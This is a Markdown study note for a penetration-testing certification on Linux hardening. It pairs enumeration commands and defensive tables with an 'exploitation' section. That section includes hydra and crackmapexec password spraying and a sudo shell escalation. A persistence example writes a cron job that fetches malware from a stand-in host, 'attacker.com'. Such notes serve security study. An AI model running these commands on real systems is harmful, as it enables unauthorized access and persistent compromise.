```markdown
---
tags:
  - cpts
  - penetration-testing
  - linux-hardening
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# 🛡️ Linux Hardening

> **🎯 Objective:** Learn how to systematically harden a Linux system to eliminate privilege escalation opportunities.

---

## 📋 Overview

Comprehensive Linux hardening eliminates most privilege escalation opportunities through systematic security configuration, regular updates, and proper access controls.

**Key Concepts:**
- Systematic Security Configuration
- Regular Updates & Patching
- Access Controls Management

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Check system version and distribution
uname -a
cat /etc/issue
lsb_release -a
```

### Service-Specific Enumeration
```bash
# List running services
systemctl list-units --type=service --state=running
netstat -tulnp

# Enumerate user accounts
getent passwd
grep '/bin/bash' /etc/passwd
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Outdated kernel and packages | Exploitable vulnerabilities | High |
| Unnecessary SUID/SGID binaries | Privilege escalation vectors | Medium |
| Weak password policies | Unauthorized access | Low to Medium |

### Misconfiguration Checklist
- [ ] Insecure cron jobs
- [ ] World-writable files and directories
- [ ] Excessive sudo permissions
- [ ] Missing security features (SELinux, AppArmor)

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Outdated Kernel & Packages
```bash
# Check for outdated packages
apt list --upgradable
dnf check-update

# Identify vulnerable services
nmap -sV <target_ip>
```

### Attack Vector 2: Unnecessary SUID/SGID Binaries
```bash
# Audit SUID/SGID binaries
find / -type f -perm -4000 -exec ls -la {} \; 2>/dev/null > suid_audit.txt

# Exploit vulnerable binaries (if found)
```

### Attack Vector 3: Weak Password Policies
```bash
# Enumerate user accounts with weak passwords
crackmapexec smb <target_ip> -u users.txt -p passwords.txt --shares
hydra -L users.txt -P passwords.txt smb://<target_ip>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Exploit misconfigured sudo permissions
sudo -l
sudo /bin/bash
```

### Persistence & Lateral Movement
```bash
# Create cron job for persistence
echo "*/5 * * * * /usr/bin/curl http://attacker.com/malware" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
Linux Hardening -> System Updates -> Kernel Security -> SUID/SGID Audit -> Weak Passwords -> Service Minimization -> Logging & Monitoring
```

> [!SUCCESS] Linux Hardening Rule of Thumb
> Regularly update and audit system configurations to prevent privilege escalation.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Outdated kernel and packages | Monitor package updates | Enable automatic updates, apply security patches |
| Unnecessary SUID/SGID binaries | Audit binary permissions | Remove or restrict SUID/SGID bits |
| Weak password policies | Password complexity checks | Enforce strong password policies |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Regularly update and patch the system to eliminate vulnerabilities.
> 2. Audit and remove unnecessary SUID/SGID binaries to prevent privilege escalation.
> 3. Implement strong password policies and monitor user accounts.

---

## 🔗 Related Topics

- [[Linux Privilege Escalation]]
- [[Configuration Management Tools]]
- [[Security Auditing]]

---

## 🧪 Practice

- [ ] HTB Room: Linux Hardening
- [ ] CTF Challenge: Secure Configuration
- [ ] Reproduce exploit manually without tools
```